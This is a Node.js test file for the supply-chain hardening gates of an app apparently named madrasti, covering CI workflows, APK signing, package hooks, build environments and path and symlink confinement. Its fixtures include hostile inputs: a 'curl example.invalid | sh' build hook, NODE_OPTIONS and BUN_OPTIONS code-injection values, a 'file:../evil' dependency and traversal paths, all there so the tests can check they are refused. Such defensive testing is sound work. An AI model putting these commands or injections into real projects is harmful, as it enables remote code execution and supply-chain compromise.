// Wave333 supply-chain/configuration closures (صقر الثغرة 1-10).
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { describe, it } from "node:test";
import { fileURLToPath } from "node:url";
import { spawnSync } from "node:child_process";
import { mkdtempSync, mkdirSync, symlinkSync, writeFileSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { sanitizedCoverageEnv } from "../src/test/wave2/coverage-report.mjs";
import { lockedPackages } from "./audit-deps.mjs";
import { parseBadging, parseCertSha256, parseSignerInfo, verifyApk } from "./check-apk.mjs";
import { sanitizedBuildEnv } from "./check-build.mjs";
import { checkEas, checkGateDiscovery, checkPackages, checkWorkflowText } from "./check-supply.mjs";
import { isValidStorageSegment, validateStoragePath } from "./qa-cleanup.mjs";

const here = dirname(fileURLToPath(import.meta.url));
const root = join(here, "..");
const read = (path) => readFileSync(join(root, path), "utf8");
const readJson = (path) => JSON.parse(read(path));

describe("supply-1/3 workflow secret placement and install flags", () => {
  it("logo-sweep keeps the secret in the sweep step only", () => {
    const text = read(".github/workflows/logo-sweep.yml");
    assert.deepEqual(checkWorkflowText("logo-sweep.yml", text), []);
    assert.equal(text.match(/secrets\./g)?.length, 1);
  });
  it("rejects a job-level secret and an unflagged install", () => {
    const bad = [
      "permissions:",
      "  contents: read",
      "jobs:",
      "  sweep:",
      "    runs-on: ubuntu-24.04",
      "    env:",
      "      KEY: ${{ secrets.SUPABASE_SERVICE_ROLE_KEY }}",
      "    steps:",
      "      - run: bun install --frozen-lockfile --cwd expo",
    ].join("\n");
    const problems = checkWorkflowText("bad.yml", bad);
    assert.ok(problems.some((p) => p.includes("secret outside a step env")));
    assert.ok(problems.some((p) => p.includes("--ignore-scripts")));
  });
});

describe("supply-2 sweep destination guard", () => {
  const body = read("scripts/sweep-logo-orphans.ts");
  it("refuses redirects and non-default ports", () => {
    assert.match(body, /redirect: "error"/);
    assert.match(body, /parsed\.port !== ""/);
  });
});

describe("supply-4/5 APK guard and eas pins", () => {
  const badging = parseBadging(
    [
      "package: name='app.madrasti.school' versionCode='7' versionName='1.3.0'",
      "minSdkVersion:'26'",
      "targetSdkVersion:'37'",
      "uses-permission: name='android.permission.INTERNET'",
      "uses-permission: name='android.permission.VIBRATE'",
      "uses-permission: name='android.permission.USE_BIOMETRIC'",
      "uses-permission: name='android.permission.USE_FINGERPRINT'",
      "uses-permission: name='app.madrasti.school.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION'",
      "launchable-activity: name='app.madrasti.school.MainActivity'  label='' icon=''",
      "native-code: 'arm64-v8a' 'armeabi-v7a'",
    ].join("\n"),
  );
  const cert = "a".repeat(64);
  it("accepts a matching lite APK and rejects mismatches", () => {
    const signerInfo = parseSignerInfo(
      [
        "Verified using v1 scheme (JAR signing): false",
        "Verified using v2 scheme (APK Signature Scheme v2): true",
        "Verified using v3 scheme (APK Signature Scheme v3): true",
        "Verified using v3.1 scheme (APK Signature Scheme v3.1): false",
        "Verified using v4 scheme (APK Signature Scheme v4): false",
        "Number of signers: 1",
        `Signer #1 certificate SHA-256 digest: ${cert}`,
      ].join("\n"),
    );
    const ok = {
      variant: "lite",
      fileName: "madrasti-lite-1.3.0.apk",
      badging,
      certSha256: cert,
      signerInfo,
      version: "1.3.0",
      versionCode: 7,
      expectedCert: cert,
    };
    assert.deepEqual(verifyApk(ok), []);
    assert.ok(verifyApk({ ...ok, variant: "modern" }).length >= 2);
    assert.ok(verifyApk({ ...ok, fileName: "app.apk" }).some((p) => p.includes("filename")));
    assert.ok(
      verifyApk({ ...ok, expectedCert: "b".repeat(64) }).some((p) => p.includes("certificate")),
    );
    assert.ok(
      verifyApk({ ...ok, badging: { ...badging, debuggable: true } }).some((p) =>
        p.includes("debuggable"),
      ),
    );
    assert.ok(
      verifyApk({
        ...ok,
        badging: { ...badging, permissions: [...badging.permissions, "android.permission.CAMERA"] },
      }).some((p) => p.includes("permissions")),
    );
    assert.ok(
      verifyApk({ ...ok, badging: { ...badging, targetSdk: 35 } }).some((p) =>
        p.includes("targetSdk"),
      ),
    );
    assert.ok(
      verifyApk({
        ...ok,
        signerInfo: { ...signerInfo, schemes: { ...signerInfo.schemes, v3: false } },
      }).some((p) => p.includes("v3")),
    );
  });
  it("parses the build-tools 37 V3.0 Signer format", () => {
    const info = parseSignerInfo(
      [
        "Verified using v1 scheme (JAR signing): false",
        "Verified using v2 scheme (APK Signature Scheme v2): true",
        "Verified using v3 scheme (APK Signature Scheme v3): true",
        "Number of signers: 1",
        `V3.0 Signer: certificate SHA-256 digest: ${cert}`,
      ].join("\n"),
    );
    assert.deepEqual(info.certSigners, [1]);
    assert.equal(info.certSha256, cert);
    assert.equal(info.signerCount, 1);
  });
  it("parses the apksigner certificate digest", () => {
    assert.equal(
      parseCertSha256(`Signer #1 certificate SHA-256 digest: ${"AB:".repeat(31)}AB`),
      "ab".repeat(32),
    );
  });
  it("eas.json is pinned and schema-clean", () => {
    assert.deepEqual(checkEas(readJson("expo/eas.json")), []);
  });
});

describe("supply-6 metro cache confinement", () => {
  const body = read("expo/metro.config.js");
  it("delegates confinement to the realpath guard", () => {
    assert.match(body, /metro-cache-guard/);
    assert.match(body, /resolveCacheRoot/);
    assert.match(body, /sweepGenerations/);
  });
});

describe("supply-7/8 pruned deps, discovery, lock count", () => {
  it("pruned dependencies stay out and expo tests are discovered", () => {
    assert.deepEqual(checkPackages(readJson("package.json"), readJson("expo/package.json")), []);
  });
  it("lock parser fails closed on a count mismatch", () => {
    const lock =
      '{\n  "packages": {\n    "react": ["react@19.0.0", "", {}, "sha512-x"],\n    "broken": ["not-a-version", "", {}, "sha512-y"]\n  }\n}';
    assert.throws(() => lockedPackages(lock), /count mismatch/);
    const good = '{\n  "packages": {\n    "react": ["react@19.0.0", "", {}, "sha512-x"]\n  }\n}';
    assert.deepEqual(lockedPackages(good), [{ name: "react", version: "19.0.0" }]);
  });
});

describe("supply-9 hardening plugin", () => {
  it("release debuggable cannot be bypassed by comments or debug", async () => {
    const { createRequire } = await import("node:module");
    const plugin = createRequire(import.meta.url)("../expo/plugins/with-madrasti-hardening.js");
    const gradle = [
      "// debuggable false",
      "android { buildTypes {",
      "  debug { debuggable true }",
      "  release { debuggable true",
      "    minifyEnabled true }",
      "} }",
    ].join("\n");
    const out = plugin.__test.applyAppBuildGradle(gradle);
    const release = out.slice(out.indexOf("release"));
    assert.match(release, /debuggable false/);
    assert.doesNotMatch(release, /debuggable true/);
    assert.equal(plugin.__test.applyAppBuildGradle(out), out);
    const plist = plugin.__test.applyInfoPlist({
      NSAppTransportSecurity: { NSAllowsLocalNetworking: true, NSAllowsArbitraryLoads: true },
    });
    assert.equal(plist.NSAppTransportSecurity.NSAllowsLocalNetworking, false);
    assert.equal(plist.NSAppTransportSecurity.NSAllowsArbitraryLoads, false);
  });
});

describe("supply-10 build environment sanitization", () => {
  it("drops secrets, keeps allowlist and VITE_* only", () => {
    const env = sanitizedBuildEnv({
      PATH: "/usr/bin",
      SUPABASE_SERVICE_ROLE_KEY: "x",
      AWS_SECRET_ACCESS_KEY: "y",
      VITE_SUPABASE_URL: "https://example.invalid",
      RANDOM: "z",
    });
    assert.equal(env.PATH, "/usr/bin");
    assert.equal(env.VITE_SUPABASE_URL, "https://example.invalid");
    assert.equal(env.SUPABASE_SERVICE_ROLE_KEY, undefined);
    assert.equal(env.AWS_SECRET_ACCESS_KEY, undefined);
    assert.equal(env.RANDOM, undefined);
    assert.equal(env.NODE_ENV, "production");
  });

  it("supplies a fabricated expected project ref for the compile gate only", () => {
    const env = sanitizedBuildEnv({ PATH: "/usr/bin" });
    assert.equal(env.VITE_EXPECTED_SUPABASE_PROJECT_REF, "aaaaaaaaaaaaaaaaaaaa");
    const kept = sanitizedBuildEnv({
      VITE_EXPECTED_SUPABASE_PROJECT_REF: "bbbbbbbbbbbbbbbbbbbb",
    });
    assert.equal(kept.VITE_EXPECTED_SUPABASE_PROJECT_REF, "bbbbbbbbbbbbbbbbbbbb");
    const empty = sanitizedBuildEnv({ VITE_EXPECTED_SUPABASE_PROJECT_REF: "  " });
    assert.equal(empty.VITE_EXPECTED_SUPABASE_PROJECT_REF, "aaaaaaaaaaaaaaaaaaaa");
  });
});

// ---------------------------------------------------------------------------
// Wave337 pentest-5 supply closures (صقر الثغرة, 12 items)
// ---------------------------------------------------------------------------

describe("pentest5-1 db guard closes every libpq channel", () => {
  const guard = (databaseUrl, extraEnv = {}) => {
    const result = spawnSync(
      "bash",
      ["-c", '. "$1"; echo GUARD_OK', "bash", join(root, "scripts/db-guard.sh")],
      {
        encoding: "utf8",
        env: { PATH: process.env.PATH, DATABASE_URL: databaseUrl, ...extraEnv },
      },
    );
    return { status: result.status, output: `${result.stdout}${result.stderr}` };
  };
  const good = "postgres://postgres:postgres@localhost:5432/madrasti_test";
  it("accepts a throwaway-named local database", () => {
    assert.equal(guard(good).status, 0, guard(good).output);
    assert.equal(guard("host=localhost dbname=throwaway user=postgres port=5432").status, 0);
  });
  it("refuses PGPORT/PGUSER/PGPASSFILE/PGSSL* and any other PG* channel", () => {
    for (const env of [
      { PGPORT: "6543" },
      { PGUSER: "postgres.ref" },
      { PGPASSFILE: "/tmp/pass" },
      { PGSSLMODE: "require" },
      { PGSSLROOTCERT: "/tmp/ca" },
      { PGSERVICEFILE: "/tmp/svc" },
      { PGCONNECT_TIMEOUT: "5" },
    ]) {
      const { status, output } = guard(good, env);
      assert.equal(status, 1, JSON.stringify(env));
      assert.match(output, /libpq environment channels/);
    }
  });
  it("refuses a tunnel port, a real database name, and a pooler user", () => {
    assert.match(
      guard("postgres://postgres:postgres@localhost:6543/madrasti_test").output,
      /tunnel to production/,
    );
    assert.match(
      guard("postgres://postgres:postgres@localhost:5432/postgres").output,
      /not throwaway-named/,
    );
    assert.match(
      guard("postgres://postgres:postgres@localhost:5432/madrasti").output,
      /not throwaway-named/,
    );
    assert.match(
      guard("postgres://postgres.abc:postgres@localhost:5432/madrasti_test").output,
      /pooler identities/,
    );
    assert.match(guard("postgres://localhost:5432/madrasti_test").output, /no user/);
    assert.match(guard("madrasti_test").output, /no user/);
  });
  it("refuses query restatement of dbname/port/user/ssl", () => {
    for (const q of ["dbname=other", "port=6543", "user=other", "sslmode=require", "password=x"])
      assert.match(guard(`${good}?${q}`).output, /may not restate/, q);
  });
});

describe("pentest5-2 gate environments drop code-execution channels", () => {
  it("build and coverage envs drop NODE_OPTIONS/BUN_OPTIONS/NODE_PATH/secrets", () => {
    const dirty = {
      PATH: "/usr/bin",
      NODE_OPTIONS: "--require /tmp/evil.js",
      BUN_OPTIONS: "--preload /tmp/evil.js",
      NODE_PATH: "/tmp/evil",
      SUPABASE_SERVICE_ROLE_KEY: "x",
      VITE_SUPABASE_URL: "https://example.invalid",
    };
    for (const env of [sanitizedBuildEnv(dirty), sanitizedCoverageEnv(dirty, "/tmp/cov")]) {
      assert.equal(env.NODE_OPTIONS, undefined);
      assert.equal(env.BUN_OPTIONS, undefined);
      assert.equal(env.NODE_PATH, undefined);
      assert.equal(env.SUPABASE_SERVICE_ROLE_KEY, undefined);
      assert.equal(env.VITE_SUPABASE_URL, "https://example.invalid");
    }
    assert.equal(sanitizedCoverageEnv(dirty, "/tmp/cov").NODE_V8_COVERAGE, "/tmp/cov");
  });
});

describe("pentest5-3 workflow checker is structural", () => {
  const base = (jobBody) =>
    [
      "name: X",
      "on:",
      "  push:",
      "    branches: [main]",
      "permissions:",
      "  contents: read",
      "jobs:",
      "  a:",
      "    runs-on: ubuntu-24.04",
      "    timeout-minutes: 5",
      ...jobBody,
    ].join("\n");
  it("accepts both real workflows", () => {
    for (const file of ["ci.yml", "logo-sweep.yml"])
      assert.deepEqual(checkWorkflowText(file, read(`.github/workflows/${file}`)), [], file);
  });
  it("refuses a secret inside run, job permissions, and comment-hidden flags", () => {
    const secretInRun = base(["    steps:", "      - run: echo ${{ secrets.KEY }}"]);
    assert.ok(
      checkWorkflowText("x.yml", secretInRun).some((p) => p.includes("secret outside a step env")),
    );
    const jobPerms = base([
      "    permissions:",
      "      contents: write",
      "    steps:",
      "      - run: echo hi",
    ]);
    assert.ok(
      checkWorkflowText("x.yml", jobPerms).some((p) => p.includes("job-level permissions")),
    );
    const commentFlags = base([
      "    steps:",
      "      - run: bun install --frozen-lockfile # --ignore-scripts --minimum-release-age=86400",
    ]);
    assert.ok(checkWorkflowText("x.yml", commentFlags).some((p) => p.includes("--ignore-scripts")));
    const splitInstall = base([
      "    steps:",
      "      - run: |",
      "          bun install \\",
      "            --frozen-lockfile --ignore-scripts --minimum-release-age=86400",
    ]);
    assert.deepEqual(checkWorkflowText("x.yml", splitInstall), []);
  });
  it("refuses anchors, duplicate keys, reusable workflows, matrix runners", () => {
    const anchor = base(["    steps:", "      - run: &x echo hi"]);
    assert.ok(checkWorkflowText("x.yml", anchor).some((p) => p.includes("anchor")));
    const dup = `${base(["    steps:", "      - run: echo hi"])}\npermissions:\n  contents: write\n`;
    assert.ok(checkWorkflowText("x.yml", dup).some((p) => p.includes("duplicate key")));
    const reusable = base(["    uses: ./.github/workflows/other.yml"]);
    assert.ok(checkWorkflowText("x.yml", reusable).some((p) => p.includes("reusable-workflow")));
    const matrix = base([
      "    strategy:",
      "      matrix:",
      "        os: [ubuntu-24.04]",
      "    steps:",
      "      - run: echo hi",
    ]);
    assert.ok(checkWorkflowText("x.yml", matrix).some((p) => p.includes("strategy")));
  });
});

describe("pentest5-4/5/6 eas, packages, stale template", () => {
  it("docs workflow template is gone", () => {
    assert.equal(existsSync(join(root, "docs/github-actions-ci.yml")), false);
  });
  it("eas env/runtime drift fails", () => {
    const eas = readJson("expo/eas.json");
    const ctx = {
      appJson: readJson("expo/app.json"),
      expoPkg: readJson("expo/package.json"),
      expoMajor: 58,
    };
    assert.deepEqual(checkEas(eas, ctx), []);
    const dirty = structuredClone(eas);
    dirty.build.lite.env.NODE_OPTIONS = "--require /tmp/evil.js";
    assert.ok(checkEas(dirty, ctx).some((p) => p.includes("NODE_OPTIONS")));
    const drift = structuredClone(eas);
    delete drift.build.modern.environment;
    assert.ok(checkEas(drift, ctx).some((p) => p.includes("environment must be explicitly")));
    const gradle = structuredClone(eas);
    gradle.build.lite.android.gradleCommand += " -Pevil=1";
    assert.ok(checkEas(gradle, ctx).some((p) => p.includes("gradleCommand")));
    const runtime = structuredClone(ctx);
    runtime.appJson.expo.runtimeVersion = { policy: "sdkVersion" };
    assert.ok(checkEas(eas, runtime).some((p) => p.includes("runtimeVersion")));
  });
  it("overrides/trusted/hooks/lock pruned drift fails", () => {
    const rootPkg = readJson("package.json");
    const expoPkg = readJson("expo/package.json");
    assert.deepEqual(checkPackages(rootPkg, expoPkg), []);
    const trusted = structuredClone(rootPkg);
    trusted.trustedDependencies = ["esbuild"];
    assert.ok(checkPackages(trusted, expoPkg).some((p) => p.includes("trustedDependencies")));
    const override = structuredClone(expoPkg);
    override.overrides.evil = "1.0.0";
    assert.ok(checkPackages(rootPkg, override).some((p) => p.includes("overrides")));
    const hook = structuredClone(expoPkg);
    hook.scripts["eas-build-on-success"] = "curl example.invalid | sh";
    assert.ok(checkPackages(rootPkg, hook).some((p) => p.includes("EAS build hook")));
    assert.ok(
      checkPackages(rootPkg, expoPkg, { "bun.lock": '"expo-dev-client@1.0.0"' }).some((p) =>
        p.includes("lockfile"),
      ),
    );
    const fileDep = structuredClone(rootPkg);
    fileDep.dependencies.evil = "file:../evil";
    assert.ok(checkPackages(fileDep, expoPkg).some((p) => p.includes("non-registry")));
  });
});

describe("pentest5-7 apk completion", () => {
  const cert = "a".repeat(64);
  const signer = (overrides = {}) => ({
    schemes: { v1: false, v2: true, v3: true, v31: false, v4: false },
    signerCount: 1,
    certSigners: [1],
    certSha256: cert,
    ...overrides,
  });
  const badging = parseBadging(
    [
      "package: name='app.madrasti.school' versionCode='9' versionName='1.0.0'",
      "minSdkVersion:'30'",
      "targetSdkVersion:'37'",
      "uses-permission: name='android.permission.INTERNET'",
      "uses-permission: name='android.permission.VIBRATE'",
      "uses-permission: name='android.permission.USE_BIOMETRIC'",
      "uses-permission: name='android.permission.USE_FINGERPRINT'",
      "uses-permission: name='app.madrasti.school.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION'",
      "launchable-activity: name='app.madrasti.school.MainActivity'",
      "native-code: 'arm64-v8a'",
    ].join("\n"),
  );
  const ok = {
    variant: "modern",
    fileName: "madrasti-modern-1.0.0.apk",
    badging,
    certSha256: cert,
    signerInfo: signer(),
    version: "1.0.0",
    versionCode: 9,
    expectedCert: cert,
  };
  it("accepts the complete shape and refuses each gap", () => {
    assert.deepEqual(verifyApk(ok), []);
    assert.ok(verifyApk({ ...ok, versionCode: 10 }).some((p) => p.includes("versionCode")));
    assert.ok(
      verifyApk({ ...ok, badging: { ...badging, targetSdk: 34 } }).some((p) =>
        p.includes("targetSdk"),
      ),
    );
    assert.ok(
      verifyApk({
        ...ok,
        badging: { ...badging, permissions: ["android.permission.CAMERA"] },
      }).some((p) => p.includes("permissions")),
    );
    assert.ok(
      verifyApk({ ...ok, signerInfo: signer({ signerCount: 2, certSigners: [1, 2] }) }).some((p) =>
        p.includes("signer count"),
      ),
    );
    assert.ok(
      verifyApk({
        ...ok,
        signerInfo: signer({ schemes: { v1: true, v2: true, v3: false } }),
      }).some((p) => p.includes("v3")),
    );
  });
});

describe("pentest5-8 hardening transforms fail closed on new forms", () => {
  it("gradle inline/Kotlin debuggable, plist exceptions, FLAG_SECURE comment", async () => {
    const { createRequire } = await import("node:module");
    const plugin = createRequire(import.meta.url)("../expo/plugins/with-madrasti-hardening.js");
    const inline =
      "android { buildTypes { debug { debuggable true } release { debuggable true } } }";
    const out = plugin.__test.applyAppBuildGradle(inline);
    assert.match(out, /release \{\n\s+debuggable false/);
    assert.equal((out.match(/debuggable true/g) ?? []).length, 1); // debug only
    const kotlin = "android { buildTypes { release { isDebuggable = true\n debuggable = true } } }";
    const kOut = plugin.__test.applyAppBuildGradle(kotlin);
    assert.doesNotMatch(kOut, /=\s*true/);
    assert.throws(() => plugin.__test.applyAppBuildGradle("android { }"), /buildTypes/);
    const plist = plugin.__test.applyInfoPlist({
      NSAppTransportSecurity: {
        NSExceptionDomains: { "example.invalid": { NSExceptionAllowsInsecureHTTPLoads: true } },
        NSAllowsArbitraryLoadsInMedia: true,
      },
    });
    assert.equal(plist.NSAppTransportSecurity.NSExceptionDomains, undefined);
    assert.equal(plist.NSAppTransportSecurity.NSAllowsArbitraryLoadsInMedia, false);
    const commented = [
      "class MainActivity {",
      "  // FLAG_SECURE window.setFlags(FLAG_SECURE)",
      "  override fun onCreate(savedInstanceState: Bundle?) {",
      "    super.onCreate(savedInstanceState)",
      "  }",
      "}",
    ].join("\n");
    const patched = plugin.__test.applyMainActivity(commented);
    assert.match(patched, /super\.onCreate\(savedInstanceState\)\n\s+window\.setFlags/);
    assert.throws(
      () => plugin.__test.applyMainActivity("class MainActivity {}"),
      /super\.onCreate anchor/,
    );
    assert.throws(
      () =>
        plugin.__test.applyAndroidManifest({
          manifest: { application: [{ $: { "tools:replace": "android:debuggable" } }] },
        }),
      /tools:replace/,
    );
    const security = createRequire(import.meta.url)("../expo/plugins/with-android-security.js");
    assert.throws(
      () => security.applyAndroidSecurity({ manifest: { application: [] } }),
      /exactly one application/,
    );
  });
  it("merged FLAG_SECURE: structural onCreate body plus single anchor (expo+supply)", async () => {
    const { createRequire } = await import("node:module");
    const plugin = createRequire(import.meta.url)("../expo/plugins/with-madrasti-hardening.js");
    const apply = plugin.__test.applyMainActivity;
    const base = [
      "class MainActivity : ReactActivity() {",
      "  override fun onCreate(savedInstanceState: Bundle?) {",
      "    super.onCreate(savedInstanceState)",
      "  }",
      "}",
    ].join("\n");
    // A real setFlags call OUTSIDE onCreate does not bypass injection.
    const outside = base.replace(
      /\n}$/,
      "\n  fun other() { window.setFlags(android.view.WindowManager.LayoutParams.FLAG_SECURE, android.view.WindowManager.LayoutParams.FLAG_SECURE) }\n}",
    );
    assert.equal((apply(outside).match(/setFlags/g) ?? []).length, 2);
    // Two super.onCreate anchors fail closed (supply side).
    assert.throws(
      () => apply(base.replace("  }", "    super.onCreate(savedInstanceState)\n  }")),
      /exactly one super\.onCreate anchor/,
    );
    // Anchor outside the onCreate body fails closed.
    const stray = base
      .replace("    super.onCreate(savedInstanceState)\n", "")
      .replace(/\n}$/, "\n  fun x() { super.onCreate(null) }\n}");
    assert.throws(() => apply(stray), /outside the onCreate body/);
    // Every later clearFlags is removed, with or without a prior setFlags.
    const cleared = apply(base).replace(
      "  }\n}",
      "    window.clearFlags(android.view.WindowManager.LayoutParams.FLAG_SECURE)\n    window.clearFlags(android.view.WindowManager.LayoutParams.FLAG_SECURE)\n  }\n}",
    );
    assert.doesNotMatch(apply(cleared), /clearFlags/);
    const clearOnly = base.replace(
      "  }\n}",
      "    window.clearFlags(android.view.WindowManager.LayoutParams.FLAG_SECURE)\n  }\n}",
    );
    const fixed = apply(clearOnly);
    assert.doesNotMatch(fixed, /clearFlags/);
    assert.match(fixed, /setFlags/);
    assert.equal(apply(fixed), fixed);
    // Two manifest applications fail closed (supply side).
    assert.throws(
      () =>
        plugin.__test.applyAndroidManifest({ manifest: { application: [{ $: {} }, { $: {} }] } }),
      /exactly one application/,
    );
  });
});

describe("pentest5-9/10 qa storage segments and sweep pagination/race", () => {
  it("segment validation refuses traversal and embedded separators", () => {
    const org = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
    assert.equal(validateStoragePath(`${org}/logo.png`, [org]), true);
    assert.equal(validateStoragePath(`${org}/../other/logo.png`, [org]), false);
    assert.equal(validateStoragePath(`${org}//logo.png`, [org]), false);
    assert.equal(validateStoragePath(`${org}/a/b/../../x`, [org]), false);
    assert.equal(isValidStorageSegment(".."), false);
    assert.equal(isValidStorageSegment("a/b"), false);
    assert.equal(isValidStorageSegment("logo-1.png"), true);
  });
  it("sweep paginates by offset and re-reads before deleting", () => {
    const body = read("scripts/sweep-logo-orphans.ts");
    assert.match(body, /offset,/);
    assert.match(body, /LOGO_LIST_CAP/);
    assert.match(body, /logoPathNow !== logoPath/);
    assert.doesNotMatch(body, /limit: 100,/);
  });
});

describe("pentest5-11 metro symlink confinement", () => {
  it("symlinked root/store/sweep targets cannot escape", async () => {
    const { createRequire } = await import("node:module");
    const guard = createRequire(import.meta.url)("../expo/scripts/metro-cache-guard.js");
    const base = mkdtempSync(join(tmpdir(), "metro-guard-"));
    const project = join(base, "project");
    mkdirSync(project);
    const sensitive = join(base, "sensitive");
    mkdirSync(sensitive);
    writeFileSync(join(sensitive, "keep.txt"), "keep");
    // Root symlink pointing at the project ancestor is refused.
    const rootLink = join(base, "root-link");
    symlinkSync(base, rootLink);
    assert.throws(() => guard.resolveCacheRoot(rootLink, project), /too broad/);
    const cacheRoot = guard.resolveCacheRoot(join(base, "cache"), project);
    // Pre-planted generation symlink to the sensitive tree is refused.
    symlinkSync(sensitive, join(cacheRoot, "gen-aaaaaaaaaaaaaaaa"));
    assert.throws(
      () => guard.ensureGenerationStore(cacheRoot, "gen-aaaaaaaaaaaaaaaa"),
      /not a real directory/,
    );
    // Sweep leaves symlinked and unstamped generations alone.
    mkdirSync(join(cacheRoot, "gen-bbbbbbbbbbbbbbbb"));
    const removed = guard.sweepGenerations(cacheRoot, "gen-cccccccccccccccc");
    assert.deepEqual(removed, []);
    assert.equal(existsSync(join(sensitive, "keep.txt")), true);
    // A genuinely stamped stale generation is removed.
    guard.ensureGenerationStore(cacheRoot, "gen-dddddddddddddddd");
    assert.deepEqual(guard.sweepGenerations(cacheRoot, "gen-cccccccccccccccc"), [
      "gen-dddddddddddddddd",
    ]);
  });
});

describe("pentest5-12 gate discovery", () => {
  it("registered gates are wired and script tests discovered exactly", () => {
    const rootPkg = readJson("package.json");
    const files = [
      "check-apk.mjs",
      "check-build.mjs",
      "check-docs.mjs",
      "check-sql-source.mjs",
      "check-supply.mjs",
      "audit-deps.mjs",
      "assemble-downloads.test.mjs",
      "assemble-fonts.test.mjs",
      "assemble-gallery.test.mjs",
      "gates.test.mjs",
      "page-requests.test.mjs",
      "supply.test.mjs",
    ];
    assert.deepEqual(checkGateDiscovery(rootPkg, files), []);
    assert.ok(
      checkGateDiscovery(rootPkg, [...files, "check-evil.mjs"]).some((p) =>
        p.includes("not in the supply-gate registry"),
      ),
    );
    assert.ok(
      checkGateDiscovery(rootPkg, [...files, "extra.test.mjs"]).some((p) =>
        p.includes("discovered script tests"),
      ),
    );
  });
});
